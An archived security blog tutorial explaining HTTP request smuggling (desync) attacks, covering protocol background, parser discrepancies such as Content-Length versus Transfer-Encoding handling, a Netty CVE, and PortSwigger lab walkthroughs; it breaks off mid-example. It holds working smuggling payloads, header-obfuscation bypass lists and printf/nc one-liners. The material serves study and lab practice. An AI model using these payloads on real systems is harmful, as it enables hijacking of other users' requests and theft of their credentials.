---
title: Help you understand HTTP Smuggling in one article
author: zedd-yu-github-io
blog_name: Zeddy's Blog
blog_url: https://zedd-yu-github-io.vercel.app/
source_url: https://zedd-yu-github-io.vercel.app/p/help-you-understand-http-smuggling-in-one-article
published_at: '2019-12-08'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- Sec
summary: This year’s Defcon 27 and Black Hat both mentioned HTTP DESYNC ATTACKS. I wanted to take the time to study it a few
  months ago, but I haven’t had much time. I r...
license: 版权归原作者所有
content_hash: sha256:35166d762d6df6a9f399c304a4b2f1748ca1b980d7ad6ebcce32fba754dd3229
---

> **原文标题**：Help you understand HTTP Smuggling in one article
> **作者 / 博客**：zedd-yu-github-io（[Zeddy's Blog](https://zedd-yu-github-io.vercel.app/)）
> **原文链接**：<https://zedd-yu-github-io.vercel.app/p/help-you-understand-http-smuggling-in-one-article>
> **发布日期**：2019-12-08 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

This year’s Defcon 27 and Black Hat both mentioned HTTP DESYNC ATTACKS. I wanted to take the time to study it a few months ago, but I haven’t had much time. I recently took a look at it.

Sorry for my bad English. If you can read Chinese, I recommend you to read this in Chinese. The Chinese part is here [一篇文章带你读懂 HTTP Smuggling 攻击](https://zeddyu.github.io/2019/12/05/HTTP-Smuggling/).

When I researched the other day, it happened that **mengchen@Knownsec 404 Team** also published an [article](https://paper.seebug.org/1049/), which also brought me more inspiration. The author’s article is very good. I strongly recommend reading it. Here I combine the author’s article with some of my own understanding. This article can also be understood as a supplement and a more detailed description of that article.

The entire article was delayed for about two months because of my time. The middle time interval may be longer, so the article will have more omissions, please forgive me. It is not easy to write. Recently, I have been paying attention to this aspect of security issues. Welcome to study and discuss together: ) Contact: emVkZHl1Lmx1QGdtYWlsLmNvbQ==

In the future, if there is a new summary, I will also send my [blog](https://zeddyu.github.io).

## TL;NR

![](https://cdn.zdy.world/gh/zeddyu/zeddyu.github.io///p/help-you-understand-http-smuggling-in-one-article/20200520131941.jpg)

Pic from <https://twitter.com/SpiderSec/status/1200413390339887104?s=19>

## TimeLine

Before we mention HTTP Smuggling, let’s take a look at the evolution process:

@Amit Klein proposed the [HTTP Response Splitting](https://dl.packetstormsecurity.net/papers/general/whitepaper_httpresponse.pdf) technology in 2004, which is the prototype of the HTTP Smuggling attack.

About HTTP Smuggling This attack method was first proposed by @Watchfire in 2005 [HTTP Request Smuggling](https://www.cgisecurity.com/lib/HTTP-Request-Smuggling.pdf).

HTTP Parameter Pollution (HPP), also known as HTTP parameter pollution, is actually a special HTTP Smuggling attack. It was first proposed by @Stefano di Paola & @Luca Carettoni at the OWASP Poland conference in 2009. It caused a big sensation and was widely used in bypassing WAF.

Defcon 24 in 2016, @regilero proposed [Hiding Wookiees In Http](https://media.defcon.org/DEF%20CON%2024/DEF%20CON%2024%20presentations/DEF%20CON%2024%20-%20Regilero-Hiding-Wookiees-In-Http.pdf), Further reveals the HTTP Smuggling attack.

Defcon 27 in 2019, @James Kettle proposed [HTTP Desync Attacks: Smashing into the Cell Next Door](<https://media.defcon.org/DEF%20CON%2027/DEF%20CON%2027%20presentations/DEFCON-> 27-albinowax-HTTP-Desync-Attacks.pdf), explained How to use PayPal vulnerability with HTTP Smuggling technology.

## Causes

However, @James Kettle’s PPT did not describe in detail what the attack was and how it was formed. At first, I still had very big doubts after reading it. Then I learned about the [HTTP Smuggling’s in the @regilero blog. Article](https://regilero.github.io/tag/Smuggling/), I have a clear understanding.

### HTTP Connection Mod

In the protocol design before `HTTP1.0`, every time a client makes an HTTP request, it needs to establish a TCP connection with the server. Modern web site pages are composed of multiple resources. We need to obtain the content of a web page, not only request HTML documents, but also various resources such as JS, CSS, and images. , It will cause the load overhead of the HTTP server to increase. So in `HTTP1.1`, `Keep-Alive` and `Pipeline` were added.

#### Keep-Alive

According to [RFC7230](https://tools.ietf.org/html/rfc7230##section-6):

> ​ HTTP/1.1 defaults to the use of “persistent connections”, allowing multiple requests and responses to be carried over a single connection. The “close” connection option is used to signal that a connection will not persist after the current request/response. HTTP implementations SHOULD support persistent connections.

Keep-Alive is used by default in HTTP/1.1, allowing multiple requests and responses to be hosted on a single connection.

> ​ The so-called `Keep-Alive`, is to add a special request header `Connection: Keep-Alive` in the HTTP request, tell the server, after receiving this HTTP request, do not close the TCP link, followed by the same target server HTTP Request, reuse this TCP link, so only need to perform a TCP handshake process, which can reduce server overhead, save resources, and speed up access. Of course, this feature is enabled by default in `HTTP1.1`.

Of course, some requests carry `Connection: close`, after the communication is completed, the server will interrupt the TCP connection.

#### Pipline

> With `Keep-Alive`, there will be a `Pipeline`, and the client can send its own HTTP request like a pipeline without waiting for the response from the server. After receiving the request, the server needs to follow the first-in first-out mechanism, strictly correlate the request and response, and then send the response to the client.
>
> Nowadays, the browser does not enable `Pipeline` by default, but the general server provides support for `Pipleline`.

The more important introduction in HTTP / 1.1 is the pipeline technology. The following is a comparison chart with and without piepeline technology:

![](https://cdn.zdy.world/gh/zeddyu/zeddyu.github.io///p/help-you-understand-http-smuggling-in-one-article/20200520134869.png)

We can clearly see that after using the pipeline, there is no need to wait for the previous request to complete its response before processing the second request. This is like asynchronous processing.

### Message Body

<https://tools.ietf.org/html/rfc7230##section-3.3>

#### Transfer-Encoding

> Transfer-Encoding is analogous to the Content-Transfer-Encoding field of MIME, which was designed to enable safe transport of binary data over a 7-bit transport service ([RFC2045], Section 6). However, safe transport has a different focus for an 8bit-clean transfer protocol. In HTTP’s case, Transfer-Encoding is primarily intended to accurately delimit a dynamically generated payload and to distinguish payload encodings that are only applied for transport efficiency or security from those that are characteristics of the selected resource.

Transfer-Encoding is a field designed to support the secure transmission of binary data by 7-bit transfer services. It is somewhat similar to Content-Transfer-Encoding in the MIME (Multipurpose Internet Mail Extensions) header. In the case of HTTP, Transfer-Encoding is mainly used to encode the payload body in a specified encoding form for secure transmission to the user. Introduced in HTTP/1.1 and deprecated in HTTP/2.

[MDN](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Transfer-Encoding) lists several attributes:

```
chunked | compress | deflate | gzip | identity
```

Here we mainly focus on chunked, a transmission encoding method, which is not mentioned for the first time in a network attack. It also used in bypassing WAF frequently.

We can see the definition specification of chunk transmission in [RFC7230](https://tools.ietf.org/html/rfc7230##section-4.1).

> 4.1. Chunked Transfer Coding
>
> The chunked transfer coding wraps the payload body in order to
> transfer it as a series of chunks, each with its own size indicator,
> followed by an OPTIONAL trailer containing header fields. Chunked
> enables content streams of unknown size to be transferred as a
> sequence of length-delimited buffers, which enables the sender to
> retain connection persistence and the recipient to know when it has
> received the entire message.
>
> ```
>  chunked-body   = *chunk
>                   last-chunk
>                   trailer-part
>                   CRLF
>
>  chunk          = chunk-size [ chunk-ext ] CRLF
>                   chunk-data CRLF
>  chunk-size     = 1*HEXDIG
>  last-chunk     = 1*("0") [ chunk-ext ] CRLF
>
>  chunk-data     = 1*OCTET ; a sequence of chunk-size octets
> ```
>
> The chunk-size field is a string of hex digits indicating the size of
> the chunk-data in octets. The chunked transfer coding is complete
> when a chunk with a chunk-size of zero is received, possibly followed
> by a trailer, and finally terminated by an empty line.
>
> A recipient MUST be able to parse and decode the chunked transfer
> coding.
>
> 4.1.1. Chunk Extensions
>
> The chunked encoding allows each chunk to include zero or more chunk
> extensions, immediately following the chunk-size, for the sake of
> supplying per-chunk metadata (such as a signature or hash),
> mid-message control information, or randomization of message body
> size.
>
> ```
>  chunk-ext      = *( ";" chunk-ext-name [ "=" chunk-ext-val ] )
>
>  chunk-ext-name = token
>  chunk-ext-val  = token / quoted-string
> ```
>
> The chunked encoding is specific to each connection and is likely to
> be removed or recoded by each recipient (including intermediaries)
> before any higher-level application would have a chance to inspect
> the extensions. Hence, use of chunk extensions is generally limited
>
> to specialized HTTP services such as “long polling” (where client and
> server can have shared expectations regarding the use of chunk
> extensions) or for padding within an end-to-end secured connection.
>
> A recipient MUST ignore unrecognized chunk extensions. A server
> ought to limit the total length of chunk extensions received in a
> request to an amount reasonable for the services provided, in the
> same way that it applies length limitations and timeouts for other
> parts of a message, and generate an appropriate 4xx (Client Error)
> response if that amount is exceeded.

If you don’t want to look too carefully here, we just need to understand what kind of structure it is. You can also refer to [Wiki: Chunked transfer encoding](https://en.wikipedia.org/wiki/Chunked_transfer_encoding), for example if we want to send the following message using chunked.

```
Wikipedia in\r\n\r\nchunks.
```

We can send it like this:

```
POSTT /xxx HTTP/1.1
Host: xxx
Content-Type: text/plain
Transfer-Encoding: chunked

4\r\n
Wiki\r\n
5\r\n
pedia\r\n
e\r\n
 in\r\n\r\nchunks.\r\n
0\r\n
\r\n
```

Here is a brief explanation. **We use `\r\n` for CRLF, so`\r\n` is two bytes **; the first number 4 indicates that there will be 4 bytes data next, which is the 4 letters of Wiki, and according to the RFC document standard, the letter Wiki part needs to be followed by `\r\n` to indicate the chunk-data part, and the number 4 needs to be followed by `\r\n` to indicate the chunk -size part, and the number is a hexadecimal number, such as the third data.

```
e\r\n
in\r\n\r\nchunks.\r\n
```

Here the first space exists, the `\r\n` in the data counts two characters, and the last `\r\n` indicates the end of the data. In this case, the first space is 1 byte + in 2 bytes letter + 2 `\r\n` counts 4 bytes + ‘chunks.’ 7 bytes letter = 14 bytes, 14 is ’e’ in hexadecimal.

The last `0\r\n\r\n` indicates the end of the chunk section.

## Background

In itself, these things are not harmful, they are used to increase the network transmission rate in various ways, but in some special cases, some corresponding security problems will occur.

> ​ In order to improve the user’s browsing speed, improve the user experience, and reduce the burden on the server, many websites use the CDN acceleration service. The simplest acceleration service is to add a reverse proxy server with caching function in front of the source station. When the user requests some static resources, it can be obtained directly from the proxy server without having to obtain it from the source server. This has a very typical topology.

Here is a picture from @mengchen :

![](https://cdn.zdy.world/gh/zeddyu/zeddyu.github.io///p/help-you-understand-http-smuggling-in-one-article/20200520133872.png)

Generally speaking, the reverse proxy and back-end server will not use pipeline technology, or even keep-alive. The measures taken by the reverse proxy is to reuse the TCP connection, because compare with the reverse proxy and back-end server, the reverse proxy server and the back-end server IP are relatively fixed, and requests from different users establish a link with the back-end server through the proxy server, and the TCP link between the two is reused.

![](https://cdn.zdy.world/gh/zeddyu/zeddyu.github.io///p/help-you-understand-http-smuggling-in-one-article/20200520139456.png)

![](https://cdn.zdy.world/gh/zeddyu/zeddyu.github.io///p/help-you-understand-http-smuggling-in-one-article/20200520130675.png)

![](https://cdn.zdy.world/gh/zeddyu/zeddyu.github.io///p/help-you-understand-http-smuggling-in-one-article/20200520134020.png)

> ​ When we send a fuzzy HTTP request to the proxy server, because the implementation of the two servers is different, the proxy server may consider this to be a HTTP request and then forward it to the source server of the back-end. However, after the source server is parsed, only part of it is a normal request, and the remaining part is a smuggling request. When the part affects the normal user’s request, the HTTP smuggling attack is implemented.

The HTTP Smuggling attack is based on the inconsistency between the reverse proxy and the backend server in parsing and processing HTTP requests. Using this difference, we can embed another HTTP request in order to achieve our purpose of “smuggling” the request. It directly shows that we can access intranet services or cause some other attacks.

## Attack Method

Since it is based on analytical differences, what analytical differences will we have? The scenario is the scenario above, but we simplify it and fix the back-end server to one, there is no certain probability. In other words, the architecture is similar to the following diagram:

```
                      User            Front           Backend
                      |               |               |
                      |------A------->|               |
                      |               |-------A------>|
                      |               |<-A(200)-------|
                      |<-A(200)-------|               |
```

We know that both Content-Length and Transfer-Encoding can be used as a way to process the body during POST data transmission. In order to facilitate reading and writing, we have the following shorthand rules for field processing priority rules:

- CL.TE: the front-end server uses the Content-Length header and the back-end server uses the Transfer-Encoding header.
- TE.CL: the front-end server uses the Transfer-Encoding header and the back-end server uses the Content-Length header.

And Front represents a typical front-end server such as a reverse proxy, and Backend represents a back-end business server that processes requests. In the following, `\r\n` is used instead of CRLF, and the length is two bytes.

### Chunks Priority On Content-Length

Some may see that this will have the same confusion as me. Is the RFC document not standardized for CL & TE parsing priorities? Yes, we can read [RFC 7230 Message Body Length](https://tools.ietf.org/html/rfc7230##section-3.3.3):

> ​ If a message is received with both a Transfer-Encoding and a Content-Length header field, the Transfer-Encoding overrides the Content-Length. Such a message might indicate an attempt to perform request smuggling (Section 9.5) or response splitting (Section 9.4) and ought to be handled as an error. A sender MUST remove the received Content-Length field prior to forwarding such a message downstream.

Although it is pointed out that TL takes precedence over CL, we can still bypass it in some ways, or that the middleware is not implemented in accordance with this RFC standard specification, which leads to differences.

For example, we use the following code to send an HTTP request:

```
printf 'GET / HTTP/1.1\r\n'\
'Host:localhost\r\n'\
'Content-length:56\r\n'\
'Transfer-Encoding: chunked\r\n'\
'Dummy:Header\r\n\r\n'\
'0\r\n'\
'\r\n'\
'GET /tmp HTTP/1.1\r\n'\
'Host:localhost\r\n'\
'Dummy:Header\r\n'\
'\r\n'\
'GET /tests HTTP/1.1\r\n'\
'Host:localhost\r\n'\
'Dummy:Header\r\n'\
'\r\n'\
| nc -q3 127.0.0.1 8080
```

The above correct resolution should be resolved into three requests:

```
GET / HTTP/1.1
Host:localhost
Content-length:56
Transfer-Encoding: chunked
Dummy:Header

0
```

```http
GET /tmp HTTP/1.1
Host:localhost
Dummy:Header
```

```http
GET /tests HTTP/1.1
Host:localhost
Dummy:Header
```

If there is a TE & CL priority problem, it will be parsed into two requests:

```
GET / HTTP/1.1[CRLF]
Host:localhost[CRLF]
Content-length:56[CRLF]
Transfer-Encoding: chunked[CRLF] (ignored and removed, hopefully)
Dummy:Header[CRLF]
[CRLF]
0[CRLF]  (start of 56 bytes of body)
[CRLF]
GET /tmp HTTP/1.1[CRLF]
Host:localhost[CRLF]
Dummy:Header[CRLF] (end of 56 bytes of body, not parsed)
```

```http
GET /tests HTTP/1.1
Host:localhost
Dummy:Header
```

### Bad Chunked Transmission

According to [RFC7230 section 3.3.3](https://tools.ietf.org/html/rfc7230##section-3.3.3) ：

> If a Transfer-Encoding header field is present in a request and the chunked transfer coding is not the final encoding, the message body length cannot be determined reliably; the server MUST respond with the 400 (Bad Request) status code and then close the connection.

When receiving `Transfer-Encoding: chunked, zorg`, it should return a 400 error.

We have a lot payloads to bypass it. Such as:

```
Transfer-Encoding: xchunked

Transfer-Encoding : chunked

Transfer-Encoding: chunked

Transfer-Encoding: x

Transfer-Encoding:[tab]chunked

GET / HTTP/1.1
 Transfer-Encoding: chunked
X: X[\n]Transfer-Encoding: chunked

Transfer-Encoding
 : chunked
```

### Null In Headers

This problem is more likely to occur in some middleware servers written in C language, because `\0` stands for the end of string character in C language. When used in the header, if we use `\0`, some middleware may appear abnormal Parsing.

Such as:

```
## 2 responses instead of 3 (2nd query is wipped out by pound, used as a body)
printf 'GET / HTTP/1.1\r\n'\
'Host:localhost\r\n'\
'Content-\0dummy: foo\r\n'\
'length: 56\r\n'\
'Transfer-Encoding: chunked\r\n'\
'Dummy:Header\r\n'\
'\r\n'\
'0\r\n'\
'\r\n'\
'GET /tmp HTTP/1.1\r\n'\
'Host:localhost\r\n'\
'Dummy:Header\r\n'\
'\r\n'\
'GET /tests HTTP/1.1\r\n'\
'Host:localhost\r\n'\
'Dummy:Header\r\n'\
'\r\n'\
| nc -q3 127.0.0.1 8080
```

When some middleware processes the above request, when it encounters `\0`, it will continue to read lines, which will also cause parsing differences.

### CRLF

According to [RFC7320 section-3.5](https://tools.ietf.org/html/rfc7230##section-3.5):

> Although the line terminator for the start-line and header fields is the sequence CRLF, a recipient MAY recognize a single LF as a line terminator and ignore any preceding CR.

In other words, in addition to CRLF, we can also use LF as EOL, but in the version of Node.js <5.6.0, the handling of CRLF is also more interesting:

```
[CR] + ? == [CR][LF]		//true
```

Suppose we have a Front server that parses CRLF normally, and the backend is a Node.js service with this vulnerability. We can send the following request:

```
GET / HTTP/1.1\r\n
Host:localhost\r\n
Dummy: Header\rZTransfer-Encoding: chunked\r\n
Content-length: 52\r\n
\r\n
0\r\n
\r\n
GET /tmp HTTP/1.1\r\n
Host:localhost\r\n
Dummy:Header\r\n
```

The front server will think that `Dummy: Header\rZTransfer-Encoding: chunked\r\n` is a header. When use CL header parsing, it will consider this a complete request, and Node.js will consider `\rZ` as a Newline, according to the parsing rule that TE takes precedence over CL, it is considered that these are two requests, resulting in parsing differences.

### Size Issue

You can also use some coded block lengths to generate parsing differences

Such as:

```
printf 'GET / HTTP/1.1\r\n'\
'Host:localhost\r\n'\
'Transfer-Encoding: chunked\r\n'\
'Dummy:Header\r\n'\
'\r\n'\
'0000000000000000000000000000042\r\n'\
'\r\n'\
'GET /tmp/ HTTP/1.1\r\n'\
'Host:localhost\r\n'\
'Transfer-Encoding: chunked\r\n'\
'\r\n'\
'0\r\n'\
'\r\n'\
| nc -q3 127.0.0.1 8080
```

Some middleware will truncate the chunk length data when parsing the chunk size data. For example, here it is shown as only taking `0000000000000000000000000000042` as `00000000000000000`, so it will be considered that these are two requests. The first request’s chunk size is 0. The second will request `/tmp`, which results in HTTP Smuggling.

### HTTP Version

This is mainly due to the problem caused by HTTP/0.9. Let’s take a look at several examples of HTTP:

HTTP v1.1

```http
GET /foo HTTP/1.1\r\n
Host: example.com\r\n
```

HTTP v1.0

```http
GET /foo HTTP/1.0\r\n
\r\n
```

HTTP v0.9

```
GET /foo\r\n
```

And HTTP/0.9 request and response packets do not have headers. Such as:

![](https://cdn.zdy.world/gh/zeddyu/zeddyu.github.io///p/help-you-understand-http-smuggling-in-one-article/20200520134497.png)

Because HTTP/0.9 response packets do not have headers, they are particularly interesting to be used in HTTP Smuggling.

![](https://cdn.zdy.world/gh/zeddyu/zeddyu.github.io///p/help-you-understand-http-smuggling-in-one-article/20200520136500.png)

The meaning of this picture is that we use HTTP/0.9 for Smuggle when HTTP Smuggling. This is not the HTTP/0.9 standard format, but because some middleware no longer supports the standard format of directly parsing HTTP/0.9, but it is still possible to parse specified HTTP version. Then the following situations may exist:

![](https://cdn.zdy.world/gh/zeddyu/zeddyu.github.io///p/help-you-understand-http-smuggling-in-one-article/20200520134449.png)

![](https://cdn.zdy.world/gh/zeddyu/zeddyu.github.io///p/help-you-understand-http-smuggling-in-one-article/20200520139919.png)

The above two figures show a rough attack flow. The 24-33664 bytes in chewy2.jpg have a complete HTTP response message. When Golang is processing HTTP/0.9, since we specified `Range: bytes=24-33664`, we can specify to obtain 24-33664 bytes of the response message, which is to obtain the HTTP message we stored in the picture, and then return it to Golang. Golang standardizes HTTP/0.9 and then remove headers. So the response looks like a new response.

![](https://cdn.zdy.world/gh/zeddyu/zeddyu.github.io///p/help-you-understand-http-smuggling-in-one-article/20200520131041.png)

When a normal user requests, if Apache reuses the TCP / IP link, it will return the HTTP message we constructed in the picture as a response packet to the user. This is also a very typical idea of HTTP Response Splitting. For details, please see the video demo [HTTP Smuggling Examples 2016](https://www.youtube.com/watch?v=lY_Mf2Fv7kI)

### Has a CL in GET

In this scenario, the body is used in the GET request, and the length of the body is indicated by Content-Length.

> GET request is not the only one that get affected. I just use it as an example because it is typical. All HTTP requests that do not carry the request body may be affected by this.

According to [RFC7230 Content-Length](https://tools.ietf.org/html/rfc7230##section-3.3.2):

> For example, a Content-Length header field is normally sent in a POST request even when the value is 0 (indicating an empty payload body). A user agent SHOULD NOT send a Content-Length header field when the request message does not contain a payload body and the method semantics do not anticipate such a body.

In the newest [RFC7231 4.3.1 GET](https://tools.ietf.org/html/rfc7231##section-4.3.1) also just mention a sentence：

> A payload within a GET request message has no defined semantics; sending a payload body on a GET request might cause some existing implementations to reject the request.

For requests that have a body field and indicate the length of the body with Content-Length, the RFC does not strictly explain how the server should handle it, so most middleware also loosely handles GET requests with a body, but this is also part of the situation Because these middlewares do not have a strict standard basis, parsing differences can also cause HTTP Smuggling attacks.

Here we give a simple and idealized example. The Front server allows body for GET requests, while the Backend server ignores GET requests with body.

When we send following requests：

```
GET / HTTP/1.1\r\n
Host: example.com\r\n
Content-Length: 41\r\n
\r\n
GET /secret HTTP/1.1\r\n
Host: example.com\r\n
\r\n
```

When the Front server processes this request, it will forward the above request to the Backend server as a complete request, and the Backend service will treat this request as two requests when processing this server.

```
GET / HTTP/1.1\r\n
Host: example.com\r\n
Content-Length: 41\r\n
\r\n
```

```http
GET /secret HTTP/1.1\r\n
Host: example.com\r\n
\r\n
```

In this way, we can successfully perform HTTP Smuggling. From this example, it is not difficult to see that if there is a HTTP Smuggling vulnerability in the scene, then the Content-Length data becomes extra important because it affects us. Whether the attack was successful and whether our HTTP request was successfully embedded in an HTTP request.

The calculation method here is similar to the previous.

```http
GET /secret HTTP/1.1\r\n					-->		"GET /secret HTTP/1.1" 20 characters in total, plus 22 characters in CRLF
Host: example.com\r\n									-->		"Host: example.com" 17 characters in total, plus 19 characters in CRLF
```

22 + 19 = 41 Bytes.

### Two Identical Fields - CL

Here we take Content-Length as an example. According to [RFC7230 section 3.3.2](https://tools.ietf.org/html/rfc7230##section-3.3.2):

> If a message is received that has multiple Content-Length header fields with field-values consisting of the same decimal value, or a single Content-Length header field with a field value containing a list of identical decimal values (e.g., “Content-Length: 42, 42”), indicating that duplicate Content-Length header fields have been generated or combined by an upstream message processor, then the recipient MUST either reject the message as invalid or replace the duplicated field-values with a single valid Content-Length field containing that decimal value prior to determining the message body length or forwarding the message.

And in the [RFC 7230 section 3.3.3](https://tools.ietf.org/html/rfc7230##section-3.3.3) also mention this:

> If a message is received without Transfer-Encoding and with either multiple Content-Length header fields having differing field-values or a single Content-Length header field having an invalid value, then the message framing is invalid and the recipient MUST treat it as an unrecoverable error. If this is a request message, the server MUST respond with a 400 (Bad Request) status code and then close the connection.

The RFC also has a relatively clear specification for this situation, but let’s assume here a relatively simple example. We send the following request:

```
GET /suzann.html HTTP/1.1\r\n
Host: example.com\r\n
Content-Length: 0\r\n
Content-Length: 46\r\n
\r\n
GET /walter.html HTTP/1.1\r\n
Host: example.com\r\n
\r\n
```

Here, we assume that the Front server uses the second Content-Length as the parsing standard, discarding the first Content-Length field or doing nothing to the first or anything else, assuming it only processes the second Content-Length field; we are assuming that the Backend server uses the first Content-Length field as the parsing standard, and ignore the second.

This is equivalent to injecting another HTTP request into the HTTP request. If the entire scenario looks like ours, there is an HTTP Smuggling attack.

For example, if the server uses the first Content-Length as the parsing standard, two HTTP requests will appear in the parsing. If the second is used as the parsing standard, it will be considered that there is only one HTTP request.

### Optional WhiteSpace

RFC7320 describes the header field like this:

> 3.2. Header Fields
>
> Each header field consists of a case-insensitive field name followed
> by a colon (":"), optional leading whitespace, the field value, and
> optional trailing whitespace.
>
> ```
>      header-field   = field-name ":" OWS field-value OWS
>
>      field-name     = token
>      field-value    = *( field-content / obs-fold )
>      field-content  = field-vchar [ 1*( SP / HTAB ) field-vchar ]
>      field-vchar    = VCHAR / obs-text
>
>      obs-fold       = CRLF 1*( SP / HTAB )
>                     ; obsolete line folding
>                     ; see Section 3.2.4
> ```
>
> The field-name token labels the corresponding field-value as having
> the semantics defined by that header field. For example, the Date
> header field is defined in Section 7.1.1.2 of [RFC7231] as containing
> the origination timestamp for the message in which it appears.

In particular, the first sentence indicates that the field should be immediately followed by `:` colon, then OWS (Optional WhiteSpace) optional space, then field value, and finally OWS optional space.

What’s wrong with this? Obviously, if there is middleware that does not strictly follow the RFC standard for this implementation, HTTP Smuggling attacks will also occur.

A typical example is CVE-2019-16869. This CVE was discovered by OPPO Meridian Internet Security Lab. It is about HTTP Smuggling vulnerability in Netty middleware.

Prior to Netty 4.1.42.Final, the processing of Header headers was using [splitHeader](<https://github.com/netty/netty/blob/netty-4.1.41.Final/codec-http/src/main/> java / io / netty / handler / codec / http / HttpObjectDecoder.java) method, where the key code is as follows:

```
for (nameEnd = nameStart; nameEnd < length; nameEnd ++) {
  char ch = sb.charAt(nameEnd);
  if (ch == ':' || Character.isWhitespace(ch)) {
    break;
  }
}
```

We don’t need to know much about other codes. Here we can know that white space is treated the same as `:` colon, that is, if there is a space, the field name before `:` will be processed normally and will not be thrown error or other operations. This is inconsistent with the specifications of the RFC standard, and parsing differences will occur.

@ Bi3g0 built a clearer schematic of the vulnerability:

![](./images/01.webp)

The example used here is to use ELB as the front server and Netty as the backend server. We send the following request:

```
POST /getusers HTTP/1.1
Host: www.backend.com
Content-Length: 64
Transfer-Encoding : chunked

0

GET /hacker HTTP/1.1
Host: www.hacker.com
hacker: hacker
```

ELB will ignore the Transfer-Encoding field, because there is a space between the colon and the colon. It does not comply with the RFC standard. It will use Content-Length as the parsing standard, so it will consider the above request as a complete request, and then throw it to the Backend server Netty. Netty will parse Transfer-Encoding first. Even if this field does not comply with the RFC standard, but because its implementation is not strict, it will split this request into two because it parses Transfer-Encoding first.

```
POST /getusers HTTP/1.1
Host: www.backend.com
Content-Length: 64
Transfer-Encoding : chunked

0
```

```http
GET /hacker HTTP/1.1
Host: www.hacker.com
hacker: hacker
```

This result in HTTP smuggling.

Netty fixed this vulnerability in 4.1.42 Final: [Correctly handle whitespaces in HTTP header names as defined by RFC72 &mldr;](https://github.com/netty/netty/pull/9585)

When we send a header request with a space between field name and colon, netty returns 400 correctly.

### CL-TE

In the next few attack methods, we can use some Labs provided by @portswigger to practice for us to deepen our understanding. [Labs-HTTP request smuggling](https://portswigger.net/web-security/request-smuggling)

Remember to cancel BurpSuite’s automatic update Content-Length function before doing it.

![](https://cdn.zdy.world/gh/zeddyu/zeddyu.github.io///p/help-you-understand-http-smuggling-in-one-article/20200520135762.jpg)

First let’s look at the situation of CL-TE: [Lab: HTTP request smuggling, basic CL.TE vulnerability](https://portswigger.net/web-security/request-smuggling/lab-basic-cl-te)

> This lab involves a front-end and back-end server, and the front-end server doesn’t support chunked encoding. The front-end server rejects requests that aren’t using the GET or POST method.
>
> To solve the lab, smuggle a request to the back-end server, so that the next request processed by the back-end server appears to use the method GPOST.

According to the chall, we only need to let the Backend server receive the GPOST method, and the scenario clearly tells us that it is a CL-TE scenario.

```
POST / HTTP/1.1
Host: ac8f1fae1e6cd77b8073213100b500d6.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

We can send above requests twice.

![](https://cdn.zdy.world/gh/zeddyu/zeddyu.github.io///p/help-you-understand-http-smuggling-in-one-article/20200520137370.jpg)

![](https://cdn.zdy.world/gh/zeddyu/zeddyu.github.io///p/help-you-understand-http-smuggling-in-one-article/20200520138381.jpg)

We can make the second method to construct the HTTP method of GPOST. For details, we can follow this flowchart to see:

```
                      User            Front           Backend
                      |               |               |
                      |--A(1A+1/2B)-->|               |
                      |               |--A(1A+1/2B)-->|
                      |               |<-A(200)-------|
                      |               |            [1/2B]
                      |<-A(200)-------|            [1/2B]
                      |--C----------->|            [1/2B]
                      |               |--C----------->| * ending B *
                      |               |<--B(200)------|
                      |<--B(200)------|               |
```

- 1A + 1/2B means request A + an incomplete query B
- A(X) : means X query is hidden in body of query A
- ending B: the 1st line of query C ends the incomplete header of query B. all others headers are added to the query. C disappears and mix C HTTP credentials with all previous B headers (cookie/bearer token/Host, etc.)

The whole process is that when we send the above request and the Front server preferentially processes with CL, it will think the following data which is 6 bytes is the body of request A.

```http
0\r\n
\r\n
G
```

This request A will be forwarded to the backend as a complete request, and when the backend server preferentially processes it with TE, it will consider follwing data is a complete request.

```
POST / HTTP/1.1
Host: ac8f1fae1e6cd77b8073213100b500d6.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0
```

But the alone letter ‘G’, it will be considered as an incomplete request. So a 1/2 B request will be generated, so it will wait for the arrival of other data at the Backend server buffer to make the 1/2 B spliced into a complete request. When we send the second request, POST will be concatenated behind G, so the HTTP Method will become the GPOST method, which is the echo that we see, the unrecognized HTTP Method GPOST.

### TE-CL

Next we look at the situation of TE-CL. Similarly, we use LAB experiments to deepen our understanding.：[Lab: HTTP request smuggling, basic TE.CL vulnerability](https://portswigger.net/web-security/request-smuggling/lab-basic-te-cl)

> This lab involves a front-end and back-end server, and the back-end server doesn’t support chunked encoding. The front-end server rejects requests that aren’t using the GET or POST method.
>
> To solve the lab, smuggle a request to the back-end server, so that the next request processed by the back-end server appears to use the method GPOST.

According to the chall, what we want to achieve is still to let the backend receive the GPOST request, and the scenario clearly tells us that it is a TE-CL scenario.

```
POST / HTTP/1.1
Host: acde1ffc1f047f9f8007186200ff00fe.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

12
GPOST / HTTP/1.1
0
```

It should be noted here that at the end you need to add two CRLFs to construct chunk data.

```
0\r\n
\r\n
```

Here we can send more than two HTTP request packets, and we can receive the response as shown below.

![](https://cdn.zdy.world/gh/zeddyu/zeddyu.github.io///p/help-you-understand-http-smuggling-in-one-article/20200520139652.png)

The process flow is similar to CL-TE. When the Front server processes this request, it will be processed first according to TE. It will consider the above request as a whole and then forward it to the Backend server. When the Backend server processes it according to CL, it will consider that `12\r\n` is the body of the first request, the following is the second request, so it will respond to GPOST as an unrecognized HTTP Method.

### Two Identical Fields - TE

Here we look at the situation where TE exists. Similarly, we use LAB experiments to deepen our understanding:[Lab: HTTP request smuggling, obfuscating the TE header](https://portswigger.net/web-security/request-smuggling/lab-ofuscating-te-header)

> This lab involves a front-end and back-end server, and the two servers handle duplicate HTTP request headers in different ways. The front-end server rejects requests that aren’t using the GET or POST method.
>
> To solve the lab, smuggle a request to the back-end server, so that the next request processed by the back-end server appears to use the method GPOST.

According to the chall, what we want to achieve is still to let the backend receive the GPOST request, and the scenario clearly tells us that it is a TE-TE scenario. In fact, this scenario can also be considered as the processing of the same field. For example, when processing two TE fields, if the second TE field is taken as the parsing standard, and the second field value is abnormal or the parsing error, it may be ignored. TE field, and CL field for parsing. For example, in this LAB, we send the following request twice.

```
POST / HTTP/1.1
